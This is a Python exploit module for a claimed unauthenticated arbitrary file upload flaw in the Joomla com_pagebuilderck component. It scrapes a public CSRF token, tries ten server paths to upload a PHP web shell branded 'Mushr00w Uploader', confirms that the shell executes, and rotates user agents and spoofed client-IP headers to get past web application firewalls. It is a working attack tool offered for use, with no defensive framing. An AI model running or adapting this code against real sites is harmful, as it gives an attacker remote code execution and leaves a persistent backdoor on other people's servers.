# function/cve_2026_56290.py
"""
CVE-2026-56290 — Joomla com_pagebuilderck Unauthenticated Arbitrary File Upload RCE

Vulnerability:
    com_pagebuilderck exposes task=browse.ajaxAddPicture which accepts multipart
    file uploads with a client-controlled `path` parameter — no auth, no type
    allow-list, no server-side CSRF check on the write task itself. The CSRF
    token is rendered into the public page and can be scraped unauthenticated.

Attack:
    GET  /index.php?option=com_pagebuilderck   -> scrape CSRF token
    POST /index.php?option=com_pagebuilderck&task=browse.ajaxAddPicture&<token>=1
         files={'file': (shell.php, ...)}
         data={'path': 'media/com_pagebuilderck/gfonts/'}
    -> JSON {"img": "<relative path>"} -> shell reachable -> RCE

Contract: exploit(target, **kwargs) -> dict
"""

import re
import random
from typing import Optional

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


VULN_ID         = "CVE-2026-56290"
VULN_NAME       = "Joomla com_pagebuilderck Unauthenticated Arbitrary File Upload RCE"
DEFAULT_TIMEOUT = 10

MARKER     = "Mushr00w Uploader"
SHELL_NAME = "Mushr00w_upl.php"

UPLOAD_TASK = "browse.ajaxAddPicture"
COMPONENT   = "com_pagebuilderck"

UPLOAD_PATHS = (
    "media/com_pagebuilderck/gfonts/",
    "images/pagebuilder/",
    "media/com_pagebuilderck/images/",
    "cache/com_pagebuilderck/",
    "media/",
    "images/",
    "uploads/",
    "tmp/",
    "templates/",
    "components/com_pagebuilderck/",
)

TOKEN_PATTERNS = (
    r'"csrf\.token"\s*:\s*"([a-f0-9]{32})"',
    r'<input[^>]+type=["\']hidden["\'][^>]+name=["\']([a-f0-9]{32})["\'][^>]+value=["\']1["\']',
    r'token=([a-f0-9]{32})',
    r'"token":"([a-f0-9]{32})"',
    r'name=["\']__csrf_token["\'][^>]+value=["\']([^"\']+)',
    r'csrfToken\s*=\s*"([^"]+)"',
    r'var token = "([^"]+)"',
    r'<input[^>]+name=["\']csrf["\'][^>]+value=["\']([^"\']+)',
    r'Joomla\.token\s*=\s*"([^"]+)"',
    r'"csrf_token":"([^"]+)"',
    r'<input[^>]+name=["\']([a-f0-9]{16,40})["\'][^>]+value=["\']1["\']',
)

USER_AGENTS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/115.0",
)

SHELL_CODE = (
    "<?php if(isset($_FILES['file'])){$t=basename($_FILES['file']['name']);"
    "echo move_uploaded_file($_FILES['file']['tmp_name'],$t)?\"<a href='$t'>$t</a>\":\"fail\";exit;}"
    "?><!DOCTYPE html><html><head><title>Upload</title>"
    "<style>*{margin:0;padding:0;box-sizing:border-box}"
    "body{font-family:system-ui,sans-serif;background:#0a0a0b;color:#e8e8ea;"
    "display:flex;align-items:center;justify-content:center;height:100vh}"
    ".p{width:420px;background:#121215;border:1px solid #00ff00;border-radius:12px;"
    "padding:22px;box-shadow:0 0 24px rgba(0,255,0,0.25)}"
    ".t{font-size:18px;font-weight:700;margin-bottom:16px;text-align:center;color:#00ff00}"
    ".f{position:relative;height:46px;border-radius:8px;border:1px dashed #00ff00;"
    "background:#0d0d10;display:flex;align-items:center;justify-content:center;"
    "padding:0 16px;margin-bottom:14px;cursor:pointer}.f:hover{border-color:#66ff66}"
    ".f span{font-size:14px;color:#00ff00;overflow:hidden;text-overflow:ellipsis;"
    "white-space:nowrap;text-align:center}.f input{position:absolute;inset:0;opacity:0;cursor:pointer}"
    ".b{display:block;margin:0 auto;width:150px;height:50px;border-radius:8px;border:none;"
    "background:#00ff00;color:#0a0a0b;font-size:17px;font-weight:700;letter-spacing:4px;"
    "cursor:pointer}.b:hover{background:#66ff66}</style></head><body>"
    "<div class=p><div class=t>Mushr00w Uploader</div>"
    "<form method=POST enctype=multipart/form-data>"
    "<div class=f><span id=n>Choose file&hellip;</span>"
    "<input type=file name=file required onchange=\"n.textContent=this.files[0]?this.files[0].name:'Choose file&hellip;'\">"
    "</div><button class=b>UPLOAD</button></form></div></body></html>"
).encode()


def _random_ua():
    return random.choice(USER_AGENTS)


def _random_ip():
    return "%d.%d.%d.%d" % (
        random.randint(1, 255), random.randint(1, 255),
        random.randint(1, 255), random.randint(1, 255),
    )


def _waf_headers(enabled=True):
    if not enabled:
        return {}
    return {
        "X-Forwarded-For": _random_ip(),
        "X-Originating-IP": _random_ip(),
        "X-Remote-IP": _random_ip(),
        "X-Client-IP": _random_ip(),
    }


def _new_session(timeout, spoof_headers=True):
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.verify = False
    h = {
        "User-Agent": _random_ua(),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "close",
    }
    h.update(_waf_headers(spoof_headers))
    s.headers.update(h)
    s._timeout = timeout
    return s


def _clean_url(u):
    if not u:
        return None
    u = u.strip().rstrip("/")
    if not u:
        return None
    if u.startswith(("http://", "https://")):
        return u
    return "http://" + u


def _grab_token(s, url, log, timeout):
    try:
        log.append(("REQUEST", "GET", url))
        r = s.get(url, timeout=timeout)
        log.append(("RESPONSE", r.status_code))
        if r.status_code != 200:
            return None, "status %d" % r.status_code
        for pat in TOKEN_PATTERNS:
            m = re.search(pat, r.text, re.I)
            if m:
                log.append(("TOKEN", m.group(1)))
                return m.group(1), None
        return None, "no csrf token found on page"
    except requests.exceptions.Timeout:
        return None, "timeout"
    except requests.exceptions.ConnectionError:
        return None, "not reachable"
    except Exception as e:
        return None, str(e)


def _push_shell(s, url, token, log, timeout, shell_name):
    last_err = "all upload paths failed"
    for path in UPLOAD_PATHS:
        up_url = "%s/index.php?option=%s&task=%s&%s=1" % (url, COMPONENT, UPLOAD_TASK, token)
        files = {"file": (shell_name, SHELL_CODE, "text/plain")}
        data = {"path": path}
        try:
            log.append(("REQUEST", "POST", up_url))
            r = s.post(up_url, timeout=timeout, files=files, data=data)
            log.append(("RESPONSE", r.status_code))
            if r.status_code != 200:
                last_err = "upload http %d at %s" % (r.status_code, path)
                continue
            try:
                j = r.json()
            except Exception:
                last_err = "non-json response at %s" % path
                continue
            img = j.get("img")
            if not img:
                last_err = "no img field in json at %s" % path
                continue
            if img.startswith("/"):
                img = img[1:]
            shell_url = "%s/%s" % (url, img)
            log.append(("REQUEST", "GET", shell_url))
            chk = s.get(shell_url, timeout=timeout)
            log.append(("RESPONSE", chk.status_code))
            if chk.status_code != 200:
                last_err = "shell http %d at %s" % (chk.status_code, shell_url)
                continue
            if MARKER in chk.text and "<?php" not in chk.text:
                log.append(("MARKER", "verified"))
                return shell_url, None
            if MARKER in chk.text and "<?php" in chk.text:
                # raw PHP, not executed -> not a usable webshell
                last_err = "raw php at %s (not executed)" % shell_url
                continue
            last_err = "marker missing at %s" % shell_url
        except Exception as e:
            last_err = "%s: %s" % (path, e)
            continue
    return None, last_err


def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            spoof_headers=True, **kwargs):
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    cleaned = _clean_url(target)
    if not cleaned:
        base_result["error"] = "invalid target url"
        return base_result

    log = []
    shell_name = SHELL_NAME
    try:
        s = _new_session(timeout, spoof_headers)
    except Exception as e:
        base_result["target"] = cleaned
        base_result["error"] = "session init failed: %s" % e
        return base_result

    shell_url = None
    error = None
    token = None
    raw_php_seen = False
    try:
        page_url = "%s/index.php?option=%s" % (cleaned, COMPONENT)
        token, err = _grab_token(s, page_url, log, timeout)
        if not token:
            error = "csrf token: %s" % err
        else:
            shell_url, err = _push_shell(s, cleaned, token, log, timeout, shell_name)
            if not shell_url:
                error = "upload: %s" % err
                if "raw php" in (err or "").lower():
                    raw_php_seen = True
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    if debug:
        for entry in log:
            print("  [%s] %s" % (entry[0], entry[-1]))

    uploaded = shell_url is not None
    # rce == marker present AND <?php absent == executed
    rce = uploaded
    success = uploaded

    if uploaded:
        summary = "shell verified: %s" % shell_url
    elif token:
        summary = "csrf token found but upload failed: %s" % error
    else:
        summary = "no csrf token / component not reachable: %s" % error

    return {
        "success": success,
        "rce": bool(rce),
        "target": cleaned,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url,
            "uploaded": uploaded,
            "shell_name": shell_name,
            "marker": MARKER,
            "csrf_token": token,
            "raw_php_seen": raw_php_seen,
            "log": [list(x) for x in log],
        },
        "error": None if uploaded else error,
    }